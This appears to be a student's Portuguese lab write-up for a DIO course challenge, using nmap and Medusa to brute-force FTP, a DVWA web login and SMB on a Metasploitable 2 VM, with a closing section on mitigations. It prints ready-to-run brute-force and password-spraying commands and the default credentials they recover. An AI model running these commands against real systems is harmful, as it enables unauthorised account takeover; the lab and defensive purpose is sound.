Desafio DIO - Brute Force com Kali Linux e Medusa

​Repositorio criado para entregar o desafio pratico da DIO sobre testes de forca bruta em ambiente controlado.
​
​Ambiente usado nos testes
​Para montar o laboratorio, o cenario utiliza duas maquinas virtuais no VirtualBox configuradas em rede interna para isolar o trafego:
​Maquina Atacante: Kali Linux (192.168.56.102)
​Maquina Alvo: Metasploitable 2 (192.168.56.101)

​1. Reconhecimento com Nmap
​Primeiro passo antes de rodar qualquer ataque foi verificar quais portas estavam abertas no alvo usando o Nmap:
​nmap -sV -p 21,80,139,445 192.168.56.101
​Servicos identificados:
​21/tcp - FTP (vsftpd 2.3.4)
​80/tcp - HTTP (Apache rodando o DVWA)
​139/tcp e 445/tcp - SMB (Samba)

​2. Wordlists criadas
​Para os testes rodarem rapido no laboratorio, criei duas listas simples com usuarios e senhas padrao do Metasploitable:
​users.txt: msfadmin, admin, user, postgres, service
​passwords.txt: 123456, password, msfadmin, admin, 12345

​3. Testes executados com Medusa
​Teste 1: Brute Force no FTP (Porta 21)
​Como o FTP envia usuario e senha sem criptografia, testei as combinacoes das listas direto na porta 21:
​medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4
​-h: IP do alvo
​-U: wordlist de usuarios
​-P: wordlist de senhas
​-M ftp: modulo do protocolo FTP

​-t 4: numero de tentativas simultaneas (threads)
​O Medusa encontrou o acesso msfadmin / msfadmin. Depois validei conectando direto pelo terminal com ftp 192.168.56.101.

​Teste 2: Formulario Web (DVWA)
​Para testar no login do DVWA (com seguranca configurada em Low), precisei pegar o PHPSESSID da sessao no navegador e passar a mensagem de erro da pagina (Login failed) para o Medusa saber quando errava:
​medusa -h 192.168.56.101 -u admin -P passwords.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m COOKIE:"PHPSESSID=SEU_COOKIE_AQUI; security=low" -m FORM-DATA:"post?username=&password=&Login=Login"
​Aqui o Medusa descobriu a senha password para o usuario admin.

​Teste 3: Password Spraying no SMB (Porta 445)
​Em vez de testar varias senhas em um usuario so (o que costuma bloquear a conta), usei o metodo de Password Spraying testando uma senha comum (msfadmin) contra toda a lista de usuarios no servico SMB:
​medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt
​Depois confirmei o acesso aos compartilhamentos usando o smbclient:
​smbclient -L //192.168.56.101 -U msfadmin

​4. O que aprendi e como proteger (Mitigacao)
​Com esses testes deu para perceber na pratica como senhas fracas e servicos antigos facilitam invasoes. Algumas formas de evitar esse tipo de ataque:
​Trocar o FTP por SFTP: O FTP passa dados em texto claro na rede. Usar SFTP garante criptografia.
​Bloquear tentativas seguidas: Configurar bloqueio temporario de conta (Account Lockout) apos 3 ou 5 erros de senha e limitar a quantidade de requisicoes por segundo.
​Usar MFA (Autenticacao de Dois Fatores): Mesmo se a senha vazar ou for descoberta no brute force, o invasor nao entra sem o segundo codigo.
​Fail2Ban: Em servidores Linux, usar o Fail2Ban para ler os logs de erro e bloquear o IP de quem estiver tentando forcar senha no firewall.
​Remover senhas padrao: Nunca deixar usuarios como admin ou msfadmin com senhas padrao de fabrica.